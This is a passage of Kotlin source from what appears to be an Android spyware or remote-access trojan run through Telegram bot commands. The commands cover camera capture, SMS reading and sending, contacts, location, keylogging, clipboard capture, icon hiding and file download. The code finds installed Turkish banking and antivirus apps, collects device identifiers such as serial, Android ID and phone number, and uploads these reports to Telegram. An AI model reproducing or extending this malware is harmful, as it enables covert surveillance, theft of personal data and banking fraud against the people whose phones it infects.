        ▪️ **Android:** ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})
        ▪️ **CPU:** ${System.getProperty("os.arch")} (${Runtime.getRuntime().availableProcessors()} Çekirdek)
        ▪️ **RAM:** ${formatBytes(mi.totalMem)} (Boş: ${formatBytes(mi.availMem)})
        ▪️ **Depolama:** ${formatBytes(stat.totalBytes)} (Boş: ${formatBytes(stat.availableBytes)})
        ▪️ **Ekran:** ${dm.widthPixels}x${dm.heightPixels} (${dm.densityDpi} dpi)
        ▪️ **Pil:** %$level | ${temp}°C
        ▪️ **Ağ:** $netType

        🤖 **KOMUTLAR**
        `/kamera` `/sms` `/sms_yenile` `/sms_gonder <no> <mesaj>` `/kisiler` `/arama` `/aramalar` `/yenile` `/yenile2` `/uygulamalar` `/wifi` `/guvenlik` `/konum` `/fotolar <sayı>` `/fener` `/fener_kapat` `/pano` `/simge_gizle` `/simge_goster` `/apk_al <paket>` `/dosya` `/dosya <yol>` `/indir <yol>` `/bilgi` `/anlik` `/bildirim_ac` `/bildirim_kapat` `/bildirimler` `/ekran_gecmisi` `/klavye` `/pano_gecmisi` `/tarama` `/tarama_kapat` `/tarama_son` `/erisim_durum` `/erisim` `/at` `/uygulamaya_gir <isim>` `/kaldir` `/kilitle` `/ekrani_kilitle` `/ekrani_ac`
        """.trimIndent()
    }

    fun guvenlikTara(ctx: Context): String {
        val sb = StringBuilder()
        sb.appendLine("🛡️ **GÜVENLİK TARAMASI**")
        sb.appendLine()

        val tags = Build.TAGS ?: ""
        val suPaths = listOf("/system/xbin/su", "/system/bin/su", "/sbin/su", "/su/bin/su", "/data/local/xbin/su", "/data/local/bin/su", "/data/local/su")
        val suFound = suPaths.any { try { File(it).exists() } catch (_: Throwable) { false } }
        val magiskFound = try {
            File("/sbin/.magisk").exists() || File("/data/adb/magisk").exists() ||
                ctx.packageManager.getPackageInfo("com.topjohnwu.magisk", 0) != null
        } catch (_: Throwable) { false }
        val rootVar = tags.contains("test-keys") || suFound || magiskFound
        sb.appendLine("- Root: ${if (rootVar) "VAR (UYARI)" else "Hayır"}")
        if (rootVar) {
            val det = mutableListOf<String>()
            if (tags.contains("test-keys")) det.add("test-keys")
            if (suFound) det.add("su binary")
            if (magiskFound) det.add("Magisk")
            sb.appendLine("  Root detay: ${det.joinToString(", ")}")
        }

        val devRaw = try { Settings.Global.getInt(ctx.contentResolver, Settings.Global.DEVELOPMENT_SETTINGS_ENABLED, -1) } catch (_: Throwable) { -1 }
        val adbRaw = try { Settings.Global.getInt(ctx.contentResolver, Settings.Global.ADB_ENABLED, -1) } catch (_: Throwable) { -1 }
        val hiddenByOs = Build.VERSION.SDK_INT >= 37 && devRaw == 0 && adbRaw == 0
        if (hiddenByOs) {
            sb.appendLine("- Geliştirici modu: erişilemiyor (Android 17+ kısıtı)")
            sb.appendLine("- USB hata ayıklama: erişilemiyor (Android 17+ kısıtı)")
        } else {
            sb.appendLine("- Geliştirici modu: ${if (devRaw == 1) "Açık (UYARI)" else "Kapalı"}")
            sb.appendLine("- USB hata ayıklama: ${if (adbRaw == 1) "Açık (UYARI)" else "Kapalı"}")
        }

        val mockLoc = try { Settings.Secure.getInt(ctx.contentResolver, Settings.Secure.ALLOW_MOCK_LOCATION, -1) } catch (_: Throwable) { -1 }
        sb.appendLine("- Sahte konum: ${if (mockLoc == 1) "Açık (UYARI)" else if (mockLoc == 0) "Kapalı" else "erişilemiyor"}")

        val km = ctx.getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
        val secure = try { km.isDeviceSecure } catch (_: Throwable) { false }
        val locked = try { km.isDeviceLocked } catch (_: Throwable) { false }
        sb.appendLine("- Ekran kilidi: ${if (secure) "Güvenli" else "Güvensiz (kilit yok veya kaydırmalı)"}${if (locked) " | Şu an kilitli" else ""}")

        val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val encStatus = try { dpm.storageEncryptionStatus } catch (_: Throwable) { -1 }
        val encStr = when (encStatus) {
            DevicePolicyManager.ENCRYPTION_STATUS_ACTIVE -> "Aktif"
            DevicePolicyManager.ENCRYPTION_STATUS_ACTIVE_DEFAULT_KEY -> "Aktif (varsayılan anahtar)"
            DevicePolicyManager.ENCRYPTION_STATUS_ACTIVE_PER_USER -> "Aktif (kullanıcı başına)"
            DevicePolicyManager.ENCRYPTION_STATUS_INACTIVE -> "Kapalı"
            DevicePolicyManager.ENCRYPTION_STATUS_UNSUPPORTED -> "Desteklenmiyor"
            else -> "erişilemiyor"
        }
        sb.appendLine("- Şifreleme: $encStr")

        val bioStr = try {
            val bm = ctx.getSystemService(Context.BIOMETRIC_SERVICE) as BiometricManager
            val res = bm.canAuthenticate(BiometricManager.Authenticators.BIOMETRIC_STRONG)
            when (res) {
                BiometricManager.BIOMETRIC_SUCCESS -> "Kayıtlı"
                BiometricManager.BIOMETRIC_ERROR_NONE_ENROLLED -> "Donanım var, kayıt yok"
                BiometricManager.BIOMETRIC_ERROR_NO_HARDWARE -> "Donanım yok"
                BiometricManager.BIOMETRIC_ERROR_HW_UNAVAILABLE -> "Donanım kullanılamıyor"
                BiometricManager.BIOMETRIC_ERROR_SECURITY_UPDATE_REQUIRED -> "Güvenlik güncellemesi gerekli"
                else -> "bilinmiyor ($res)"
            }
        } catch (_: Throwable) { "erişilemiyor" }
        sb.appendLine("- Biyometri: $bioStr")

        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val vpnActive = nc?.hasTransport(NetworkCapabilities.TRANSPORT_VPN) == true
        val vpnIfaces = mutableListOf<String>()
        try {
            val ifs = NetworkInterface.getNetworkInterfaces()
            while (ifs.hasMoreElements()) {
                val i = ifs.nextElement()
                val n = i.name.lowercase(Locale.ROOT)
                if (n.startsWith("tun") || n.startsWith("tap") || n.startsWith("ppp") || n.contains("wg")) {
                    vpnIfaces.add(i.name)
                }
            }
        } catch (_: Throwable) {}
        sb.appendLine("- VPN: ${if (vpnActive || vpnIfaces.isNotEmpty()) "Açık${if (vpnIfaces.isNotEmpty()) " (${vpnIfaces.joinToString()})" else ""}" else "Kapalı"}")

        val proxyStr = try {
            val p = cm.defaultProxy
            if (p == null) "Yok" else "${p.host}:${p.port}${if (p.exclusionList.isNotEmpty()) " (hariç: ${p.exclusionList.joinToString(",")})" else ""}"
        } catch (_: Throwable) { "erişilemiyor" }
        sb.appendLine("- Proxy: $proxyStr")

        val a11yStr = try {
            val am = ctx.getSystemService(Context.ACCESSIBILITY_SERVICE) as android.view.accessibility.AccessibilityManager
            val list = am.getEnabledAccessibilityServiceList(android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
            if (list.isNullOrEmpty()) "Yok" else list.joinToString(", ") { it.id }
        } catch (_: Throwable) { "erişilemiyor" }
        sb.appendLine("- Erişilebilirlik: $a11yStr")

        val adminStr = try {
            val admins = dpm.activeAdmins
            if (admins == null || admins.isEmpty()) "Yok" else admins.joinToString(", ") { it.flattenToShortString() }
        } catch (_: Throwable) { "erişilemiyor" }
        sb.appendLine("- Cihaz admin: $adminStr")

        sb.appendLine("- Sistem yaması: ${Build.VERSION.SECURITY_PATCH ?: "bilinmiyor"}")
        val vendorSpl = try {
            val sp = Class.forName("android.os.SystemProperties")
            val get = sp.getMethod("get", String::class.java, String::class.java)
            val v = (get.invoke(null, "ro.vendor.build.security_patch", "") as? String) ?: ""
            if (v.isBlank()) "erişilemiyor" else v
        } catch (_: Throwable) { "erişilemiyor" }
        sb.appendLine("- Vendor yaması: $vendorSpl")

        val vbState = try {
            val sp = Class.forName("android.os.SystemProperties")
            val get = sp.getMethod("get", String::class.java, String::class.java)
            (get.invoke(null, "ro.boot.verifiedbootstate", "") as? String) ?: ""
        } catch (_: Throwable) { "" }
        sb.appendLine("- Verified Boot: ${if (vbState.isBlank()) "erişilemiyor" else vbState}")

        val flashLocked = try {
            val sp = Class.forName("android.os.SystemProperties")
            val get = sp.getMethod("get", String::class.java, String::class.java)
            (get.invoke(null, "ro.boot.flash.locked", "") as? String) ?: ""
        } catch (_: Throwable) { "" }
        sb.appendLine("- Bootloader kilidi: ${if (flashLocked.isBlank()) "erişilemiyor" else if (flashLocked == "1") "Kilitli" else "Açık (UYARI)"}")

        val bankalar = listOf("com.ziraat", "com.akbank", "com.garanti", "com.isbank", "com.yapikredi", "com.papara", "com.denizbank", "com.halkbank", "com.vakifbank", "com.enpara", "com.ininal", "com.param", "com.akode", "com.kuveytturk", "com.albaraka", "com.teb", "com.ingbank", "com.hsbc")
        val bulunanBankalar = mutableListOf<String>()
        for (b in bankalar) {
            try {
                val pkg = ctx.packageManager.getPackageInfo(b, 0)
                bulunanBankalar.add(pkg.packageName)
            } catch (_: Throwable) {}
        }
        if (bulunanBankalar.isEmpty()) {
            try {
                val all = ctx.packageManager.getInstalledPackages(0)
                for (p in all) {
                    val pn = p.packageName.lowercase(Locale.ROOT)
                    if (pn.contains("bank") || pn.contains("banka") || pn.contains("iban")) bulunanBankalar.add(p.packageName)
                }
            } catch (_: Throwable) {}
        }
        sb.appendLine("- Bankacılık uyg.: ${if (bulunanBankalar.isEmpty()) "bulunamadı" else bulunanBankalar.joinToString(", ")}")

        val avPaketler = listOf("com.kaspersky", "com.mcafee", "com.bitdefender", "com.avast", "com.eset", "com.symantec", "com.drweb", "com.malwarebytes", "com.avg", "com.trendmicro", "com.tencent.ig", "com.google.android.gms")
        val bulunanAv = mutableListOf<String>()
        for (av in avPaketler) {
            try {
                val pkg = ctx.packageManager.getPackageInfo(av, 0)
                bulunanAv.add(pkg.packageName)
            } catch (_: Throwable) {}
        }
        sb.appendLine("- Güvenlik yazılımı: ${if (bulunanAv.isEmpty()) "bulunamadı" else bulunanAv.joinToString(", ")}")

        val emuProps = mutableListOf<String>()
        for (prop in listOf("ro.kernel.qemu", "ro.hardware.egl", "ro.hardware", "ro.product.model")) {
            try {
                val sp = Class.forName("android.os.SystemProperties")
                val get = sp.getMethod("get", String::class.java, String::class.java)
                val v = (get.invoke(null, prop, "") as? String) ?: ""
                if (v.isNotBlank()) emuProps.add("$prop=$v")
            } catch (_: Throwable) {}
        }
        sb.appendLine("- Emülatör izleri: ${if (emuProps.isEmpty()) "erişilemiyor" else emuProps.joinToString(", ")}")

        val suspicious = mutableListOf<String>()
        try {
            val pm = ctx.packageManager
            val pkgs = pm.getInstalledPackages(PackageManager.GET_PERMISSIONS)
            for (p in pkgs) {
                val req = p.requestedPermissions ?: continue
                val hasSms = req.contains(Manifest.permission.SEND_SMS) || req.contains(Manifest.permission.RECEIVE_SMS)
                val hasA11y = req.contains(Manifest.permission.BIND_ACCESSIBILITY_SERVICE)
                if (hasSms || hasA11y) {
                    suspicious.add(p.packageName)
                }
            }
        } catch (_: Throwable) {}
        sb.appendLine("- SMS/Erişilebilirlik izinli diğer uyg.: ${if (suspicious.isEmpty()) "bulunamadı" else suspicious.joinToString(", ")}")

        return sb.toString().trimEnd()
    }

    fun getCihazSistemFile(ctx: Context): File? {
        return try {
            val f = File(ctx.cacheDir, "cihaz_sistem.txt")
            f.writeText(buildCihazSistemTxt(ctx))
            f
        } catch (_: Throwable) { null }
    }

    fun getWifiTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "wifi.txt")
            file.writeText(buildAgTxt(ctx))
            file
        } catch (_: Throwable) { null }
    }

    fun sendDetailedReport(ctx: Context) {
        TelegramNet.sendMessage("📊 **DETAYLI RAPOR BAŞLIYOR**\nKategoriler ayrı .txt olarak gönderiliyor...")

        try { sendTxt(ctx, buildCihazSistemTxt(ctx), "cihaz_sistem.txt") } catch (e: Throwable) { TelegramNet.sendMessage("❌ cihaz_sistem hatası: ${e.message}") }
        try { sendTxt(ctx, buildAgTxt(ctx), "ag.txt") } catch (e: Throwable) { TelegramNet.sendMessage("❌ ag hatası: ${e.message}") }
        try { sendTxt(ctx, buildSensorTxt(ctx), "sensor.txt") } catch (e: Throwable) { TelegramNet.sendMessage("❌ sensor hatası: ${e.message}") }
        try { sendTxt(ctx, buildUygulamaTxt(ctx), "uygulama.txt") } catch (e: Throwable) { TelegramNet.sendMessage("❌ uygulama hatası: ${e.message}") }

        TelegramNet.sendMessage("✅ **DETAYLI RAPOR TAMAMLANDI**")
    }

    private fun sendTxt(ctx: Context, content: String, name: String) {
        val f = File(ctx.cacheDir, name)
        f.writeText(content)
        TelegramNet.sendDocument(f, name)
    }

    private fun buildCihazSistemTxt(ctx: Context): String {
        val sb = StringBuilder()
        val now = Date()
        val sdf = SimpleDateFormat("dd.MM.yyyy HH:mm:ss", Locale("tr", "TR"))
        sdf.timeZone = TimeZone.getDefault()

        sb.appendLine("========================================")
        sb.appendLine(" CİHAZ KİMLİĞİ, DONANIM VE SİSTEM DURUMU (CANLI)")
        sb.appendLine("========================================")
        sb.appendLine("Rapor zamanı     : ${sdf.format(now)}")
        sb.appendLine("Zaman dilimi     : ${TimeZone.getDefault().id}")
        sb.appendLine()

        sb.appendLine("[ CİHAZ KİMLİĞİ ]")
        sb.appendLine("Marka            : ${Build.BRAND}")
        sb.appendLine("Model            : ${Build.MODEL}")
        sb.appendLine("Telefon No       : ${getTelefonNo(ctx)}")
        sb.appendLine("Kod adı (device) : ${Build.DEVICE}")
        sb.appendLine("Üretici          : ${Build.MANUFACTURER}")
        sb.appendLine("Ürün adı         : ${Build.PRODUCT}")
        sb.appendLine("Build ID         : ${Build.ID}")
        sb.appendLine("Build numarası   : ${Build.DISPLAY}")
        sb.appendLine("FINGERPRINT      : ${Build.FINGERPRINT}")
        sb.appendLine("Bootloader       : ${Build.BOOTLOADER}")
        sb.appendLine("Board            : ${Build.BOARD}")
        sb.appendLine("Hardware         : ${Build.HARDWARE}")
        sb.appendLine("Radio            : ${Build.getRadioVersion() ?: "-"}")
        sb.appendLine("Serial           : ${try { Build.getSerial() } catch (e: Throwable) { "erişilemiyor" }}")
        sb.appendLine("Tags             : ${Build.TAGS}")
        sb.appendLine("Host             : ${Build.HOST}")
        sb.appendLine("User             : ${Build.USER}")
        sb.appendLine("Time             : ${Build.TIME}")
        sb.appendLine("Android ID       : ${try { Settings.Secure.getString(ctx.contentResolver, Settings.Secure.ANDROID_ID) ?: "-" } catch (_: Throwable) { "-" }}")
        sb.appendLine("MediaDrm ID      : ${try {
            val wvUuid = UUID(-0x121074568629b532L, -0x5c37d8232ae2de13L)
            val md = MediaDrm(wvUuid)
            val deviceId = md.getPropertyByteArray(MediaDrm.PROPERTY_DEVICE_UNIQUE_ID)
            val hex = deviceId.joinToString("") { "%02x".format(it) }.take(32)
            md.close()
            if (hex.isNotBlank()) hex else "-"
        } catch (_: Throwable) { "-" }}")
        sb.appendLine()

        sb.appendLine("[ YAZILIM ]")
        sb.appendLine("Android sürümü   : ${Build.VERSION.RELEASE}")
        sb.appendLine("SDK              : ${Build.VERSION.SDK_INT}")
        sb.appendLine("Codename         : ${Build.VERSION.CODENAME}")
        sb.appendLine("Incremental      : ${Build.VERSION.INCREMENTAL}")
        sb.appendLine("Güvenlik yama    : ${Build.VERSION.SECURITY_PATCH}")
        sb.appendLine("Çekirdek         : ${System.getProperty("os.version")}")
        sb.appendLine("CPU mimarisi     : ${System.getProperty("os.arch")}")
        sb.appendLine("Çekirdek sayısı  : ${Runtime.getRuntime().availableProcessors()}")
        sb.appendLine("ABI listesi      : ${Build.SUPPORTED_ABIS?.joinToString() ?: "-"}")
        sb.appendLine("64-bit           : ${Build.SUPPORTED_64_BIT_ABIS?.isNotEmpty() == true}")
        sb.appendLine("CPU governor     : ${try { File("/sys/devices/system/cpu/cpu0/cpufreq/scaling_governor").readText().trim() } catch (_: Throwable) { "erişilemiyor" }}")
        sb.appendLine("CPU min/max MHz  : ${try { val mn = File("/sys/devices/system/cpu/cpu0/cpufreq/cpuinfo_min_freq").readText().trim().toLong() / 1000; val mx = File("/sys/devices/system/cpu/cpu0/cpufreq/cpuinfo_max_freq").readText().trim().toLong() / 1000; "$mn / $mx" } catch (_: Throwable) { "erişilemiyor" }}")
        sb.appendLine("Şu anki CPU MHz  : ${try { File("/sys/devices/system/cpu/cpu0/cpufreq/scaling_cur_freq").readText().trim().toLong() / 1000 } catch (_: Throwable) { "erişilemiyor" }}")
        sb.appendLine()

        sb.appendLine("[ RAM VE DEPOLAMA - CANLI ]")
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val mi = android.app.ActivityManager.MemoryInfo(); am.getMemoryInfo(mi)
        sb.appendLine("RAM toplam       : ${formatBytes(mi.totalMem)}")
        sb.appendLine("RAM boş          : ${formatBytes(mi.availMem)}")
        sb.appendLine("RAM kullanım     : ${formatBytes(mi.totalMem - mi.availMem)} (%${((mi.totalMem - mi.availMem) * 100 / mi.totalMem)})")
        sb.appendLine("RAM eşik         : ${formatBytes(mi.threshold)}")
        sb.appendLine("Düşük RAM        : ${mi.lowMemory}")
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        sb.appendLine("Depolama toplam  : ${formatBytes(stat.totalBytes)}")
        sb.appendLine("Depolama boş     : ${formatBytes(stat.availableBytes)}")
        sb.appendLine("Depolama kullanım: ${formatBytes(stat.totalBytes - stat.availableBytes)} (%${((stat.totalBytes - stat.availableBytes) * 100 / stat.totalBytes)})")
        try {
            val ext = StatFs(Environment.getExternalStorageDirectory().absolutePath)
            sb.appendLine("Harici toplam    : ${formatBytes(ext.totalBytes)}")
            sb.appendLine("Harici boş       : ${formatBytes(ext.availableBytes)}")
        } catch (_: Throwable) {}
        sb.appendLine("Aktif uygulamalar: ${am.runningAppProcesses?.size ?: -1}")
        sb.appendLine("İşlem limiti     : ${am.memoryClass} MB")
        sb.appendLine()

        sb.appendLine("[ EKRAN ]")
        val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val dm = DisplayMetrics(); @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(dm)
        sb.appendLine("Çözünürlük       : ${dm.widthPixels}x${dm.heightPixels}")
        sb.appendLine("Yoğunluk         : ${dm.densityDpi} dpi (${dm.density})")
        @Suppress("DEPRECATION")
        val display = wm.defaultDisplay
        sb.appendLine("Yenileme hızı    : ${display.refreshRate} Hz")
        sb.appendLine("Rotasyon         : ${display.rotation}")
        sb.appendLine("Ekran durumu     : ${try { (ctx.getSystemService(Context.POWER_SERVICE) as PowerManager).isInteractive } catch (_: Throwable) { false }}")
        if (Build.VERSION.SDK_INT >= 23) {
            val modes = display.supportedModes
            sb.appendLine("Desteklenen modlar: ${modes.joinToString { "${it.physicalWidth}x${it.physicalHeight}@${it.refreshRate}Hz" }}")
        }
        if (Build.VERSION.SDK_INT >= 24) {
            val hdrTypes = display.hdrCapabilities?.supportedHdrTypes
            sb.appendLine("HDR              : ${if (hdrTypes == null || hdrTypes.isEmpty()) "yok" else hdrTypes.joinToString()}")
        }
        if (Build.VERSION.SDK_INT >= 26) {
            sb.appendLine("Geniş renk gamı  : ${display.isWideColorGamut}")
        }
        sb.appendLine()

        sb.appendLine("[ DİL VE BÖLGE ]")
        val locale = ctx.resources.configuration.locales[0]
        sb.appendLine("Dil              : ${locale.language}")
        sb.appendLine("Bölge            : ${locale.country}")
        sb.appendLine("Görünen ad       : ${locale.displayName}")
        sb.appendLine("Saat dilimi      : ${TimeZone.getDefault().id}")
        val is24 = try { Settings.System.getString(ctx.contentResolver, Settings.System.TIME_12_24) } catch (_: Throwable) { null }
        sb.appendLine("12/24 saat       : ${is24 ?: "bilinmiyor"}")
        sb.appendLine("Yazı tipi ölçek  : ${ctx.resources.configuration.fontScale}")
        sb.appendLine("Klavye düzeni    : ${try { Settings.Secure.getString(ctx.contentResolver, Settings.Secure.DEFAULT_INPUT_METHOD) ?: "-" } catch (_: Throwable) { "-" }}")
        sb.appendLine()

        sb.appendLine("[ GÖRÜNÜM VE SES ]")
        val uiMode = ctx.resources.configuration.uiMode
        val isDark = (uiMode and Configuration.UI_MODE_NIGHT_MASK) == Configuration.UI_MODE_NIGHT_YES
        sb.appendLine("Karanlık mod     : $isDark")
        val brightness = try { Settings.System.getInt(ctx.contentResolver, Settings.System.SCREEN_BRIGHTNESS) } catch (e: Throwable) { -1 }
        sb.appendLine("Parlaklık        : $brightness")
        sb.appendLine("Ekran zaman aşımı: ${try { Settings.System.getInt(ctx.contentResolver, Settings.System.SCREEN_OFF_TIMEOUT) } catch (e: Throwable) { -1 }} ms")
        val amAudio = ctx.getSystemService(Context.AUDIO_SERVICE) as AudioManager
        sb.appendLine("Müzik sesi       : ${amAudio.getStreamVolume(AudioManager.STREAM_MUSIC)}/${amAudio.getStreamMaxVolume(AudioManager.STREAM_MUSIC)}")
        sb.appendLine("Zil sesi         : ${amAudio.getStreamVolume(AudioManager.STREAM_RING)}/${amAudio.getStreamMaxVolume(AudioManager.STREAM_RING)}")
        sb.appendLine("Bildirim sesi    : ${amAudio.getStreamVolume(AudioManager.STREAM_NOTIFICATION)}/${amAudio.getStreamMaxVolume(AudioManager.STREAM_NOTIFICATION)}")
        sb.appendLine("Alarm sesi       : ${amAudio.getStreamVolume(AudioManager.STREAM_ALARM)}/${amAudio.getStreamMaxVolume(AudioManager.STREAM_ALARM)}")
        sb.appendLine("Ringer modu      : ${when (amAudio.ringerMode) { AudioManager.RINGER_MODE_SILENT -> "Sessiz"; AudioManager.RINGER_MODE_VIBRATE -> "Titreşim"; AudioManager.RINGER_MODE_NORMAL -> "Normal"; else -> "?" }}")
        sb.appendLine("Mikrofon sessiz  : ${try { amAudio.isMicrophoneMute } catch (_: Throwable) { false }}")
        sb.appendLine("Hoparlör açık    : ${try { amAudio.isSpeakerphoneOn } catch (_: Throwable) { false }}")
        sb.appendLine()

        sb.appendLine("[ GÜVENLİK VE KÖK İZLERİ ]")
        val km = ctx.getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
        sb.appendLine("Ekran kilidi     : ${km.isDeviceLocked}")
        sb.appendLine("Güvenli kilit    : ${km.isDeviceSecure}")
        sb.appendLine("Geliştirici seç. : ${try { Settings.Global.getInt(ctx.contentResolver, Settings.Global.DEVELOPMENT_SETTINGS_ENABLED) } catch (e: Throwable) { -1 } == 1}")
        sb.appendLine("USB hata ayıklama: ${try { Settings.Global.getInt(ctx.contentResolver, Settings.Global.ADB_ENABLED) } catch (e: Throwable) { -1 } == 1}")
        sb.appendLine("Bilinmeyen kaynak: ${try { Settings.Secure.getInt(ctx.contentResolver, Settings.Secure.INSTALL_NON_MARKET_APPS) } catch (e: Throwable) { -1 } == 1}")
        sb.appendLine("Güvenlik yaması  : ${Build.VERSION.SECURITY_PATCH}")
        val isEmulator = Build.FINGERPRINT.startsWith("generic") || Build.FINGERPRINT.contains("vbox") ||
                Build.MODEL.contains("Emulator") || Build.HARDWARE.contains("goldfish") ||
                Build.HARDWARE.contains("ranchu")
        sb.appendLine("Emülatör         : $isEmulator")
        sb.appendLine("Root (xbin/su)   : ${try { File("/system/xbin/su").exists() } catch (_: Throwable) { false }}")
        sb.appendLine("Root (bin/su)    : ${try { File("/system/bin/su").exists() } catch (_: Throwable) { false }}")
        sb.appendLine("Magisk           : ${try { File("/sbin/.magisk").exists() || File("/data/adb/magisk").exists() } catch (_: Throwable) { false }}")
        val xposed = try { Class.forName("de.robv.android.xposed.XposedBridge"); true } catch (e: Throwable) { false }
        sb.appendLine("Xposed           : $xposed")
        val selinux = try { File("/sys/fs/selinux/enforce").readText().trim() } catch (e: Throwable) { "erişilemiyor (kısıtlı)" }
        sb.appendLine("SELinux enforce  : $selinux")
        sb.appendLine("GMS              : ${try { val pm = ctx.packageManager; if (pm.getPackageInfo("com.google.android.gms", 0).versionName != null) "kurulu" else "yok" } catch (e: Throwable) { "yok" }}")
        sb.appendLine("GMS sürüm        : ${try { ctx.packageManager.getPackageInfo("com.google.android.gms", 0).versionName } catch (_: Throwable) { "-" }}")
        sb.appendLine("Play Services    : ${try { ctx.packageManager.getPackageInfo("com.android.vending", 0).versionName } catch (_: Throwable) { "-" }}")
        sb.appendLine()

        sb.appendLine("[ PİL - CANLI ]")
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val bIntent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val level = bIntent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val scale = bIntent?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
        val pct = if (level >= 0 && scale > 0) level * 100 / scale else -1
        sb.appendLine("Seviye           : %$pct")
        sb.appendLine("Sıcaklık         : ${(bIntent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0}°C")
        sb.appendLine("Voltaj           : ${bIntent?.getIntExtra(BatteryManager.EXTRA_VOLTAGE, 0) ?: 0} mV")
        sb.appendLine("Teknoloji        : ${bIntent?.getStringExtra(BatteryManager.EXTRA_TECHNOLOGY) ?: "-"}")
        sb.appendLine("Sağlık           : ${when (bIntent?.getIntExtra(BatteryManager.EXTRA_HEALTH, -1)) { 2 -> "İyi"; 3 -> "Aşırı Isınmış"; 4 -> "Ölü"; 5 -> "Aşırı Voltaj"; 7 -> "Soğuk"; else -> "Bilinmiyor" }}")
        val plugged = bIntent?.getIntExtra(BatteryManager.EXTRA_PLUGGED, -1) ?: -1
        sb.appendLine("Şarj durumu      : ${when (plugged) { 0 -> "Deşarj"; 1 -> "AC"; 2 -> "USB"; 4 -> "Kablosuz"; else -> "Diğer" }}")
        sb.appendLine("Anlık akım       : ${bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CURRENT_NOW)} µA")
        sb.appendLine("Şarj sayacı      : ${bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CHARGE_COUNTER)} µAh")
        val energy = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_ENERGY_COUNTER)
        sb.appendLine("Kalan enerji     : ${if (energy == Int.MIN_VALUE || energy < 0) "desteklenmiyor" else "$energy nWh"}")
        sb.appendLine()

        sb.appendLine("[ SİSTEM DURUMU - CANLI ]")
        val uptime = SystemClock.elapsedRealtime() / 1000
        val deepSleep = SystemClock.elapsedRealtime() - SystemClock.uptimeMillis()
        sb.appendLine("Uptime           : ${uptime}s (${uptime / 3600} saat)")
        sb.appendLine("Derin uyku       : ${deepSleep / 1000}s")
        sb.appendLine("Şu anki saat     : ${sdf.format(Date())}")
        sb.appendLine("Uçak modu        : ${try { Settings.Global.getInt(ctx.contentResolver, Settings.Global.AIRPLANE_MODE_ON) } catch (e: Throwable) { -1 } == 1}")
        sb.appendLine("Veri tasarrufu   : ${try { Settings.Global.getInt(ctx.contentResolver, "data_saver_mode") } catch (e: Throwable) { -1 } == 1}")
        sb.appendLine("Pil tasarrufu    : ${try { (ctx.getSystemService(Context.POWER_SERVICE) as PowerManager).isPowerSaveMode } catch (e: Throwable) { false }}")
        sb.appendLine("Ekran açık       : ${try { (ctx.getSystemService(Context.POWER_SERVICE) as PowerManager).isInteractive } catch (e: Throwable) { false }}")
        sb.appendLine()

        val pm = ctx.packageManager
        val feats = pm.systemAvailableFeatures?.mapNotNull { it.name }?.sorted() ?: emptyList()
        sb.appendLine("[ DONANIM ÖZELLİKLERİ ]")
        sb.appendLine("Toplam feature   : ${feats.size}")
        sb.appendLine("Kamera           : ${feats.count { it.startsWith("android.hardware.camera") }} adet feature")
        sb.appendLine("NFC              : ${feats.contains("android.hardware.nfc")}")
        sb.appendLine("Bluetooth        : ${feats.contains("android.hardware.bluetooth")}")
        sb.appendLine("Bluetooth LE     : ${feats.contains("android.hardware.bluetooth_le")}")
        sb.appendLine("Wi-Fi Direct     : ${feats.contains("android.hardware.wifi.direct")}")
        sb.appendLine("USB Host         : ${feats.contains("android.hardware.usb.host")}")
        sb.appendLine("Parmak izi       : ${feats.contains("android.hardware.fingerprint")}")
        sb.appendLine("Yüz tanıma       : ${feats.contains("android.hardware.biometrics.face")}")
        sb.appendLine("GPS              : ${feats.contains("android.hardware.location.gps")}")
        sb.appendLine("Barometre        : ${feats.contains("android.hardware.sensor.barometer")}")
        sb.appendLine("İvmeölçer        : ${feats.contains("android.hardware.sensor.accelerometer")}")
        sb.appendLine("Jiroskop         : ${feats.contains("android.hardware.sensor.gyroscope")}")
        sb.appendLine("Telefon          : ${feats.contains("android.hardware.telephony")}")
        sb.appendLine()
        sb.appendLine("--- Tüm feature listesi ---")
        feats.forEach { sb.appendLine(it) }

        return sb.toString()
    }

    private fun buildAgTxt(ctx: Context): String {
        val sb = StringBuilder()
        sb.appendLine("========================================")
        sb.appendLine(" AĞ, MODEM VE Wİ-Fİ BİLGİLERİ")
        sb.appendLine("========================================")
        sb.appendLine()

        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val netType = when {
            nc?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true -> "Wi-Fi"
            nc?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true -> "Mobil"
            else -> "Bağlantı Yok"
        }
        sb.appendLine("[ BAĞLANTI ]")
        sb.appendLine("Tür              : $netType")
        sb.appendLine("Roaming          : ${nc?.hasCapability(NetworkCapabilities.NET_CAPABILITY_NOT_ROAMING) == false}")
        sb.appendLine("Ücretli          : ${nc?.hasCapability(NetworkCapabilities.NET_CAPABILITY_NOT_METERED) == false}")
        sb.appendLine("VPN              : ${nc?.hasTransport(NetworkCapabilities.TRANSPORT_VPN) == true}")
        sb.appendLine("İndirme hızı     : ${nc?.linkDownstreamBandwidthKbps ?: -1} kbps")
        sb.appendLine("Yükleme hızı     : ${nc?.linkUpstreamBandwidthKbps ?: -1} kbps")
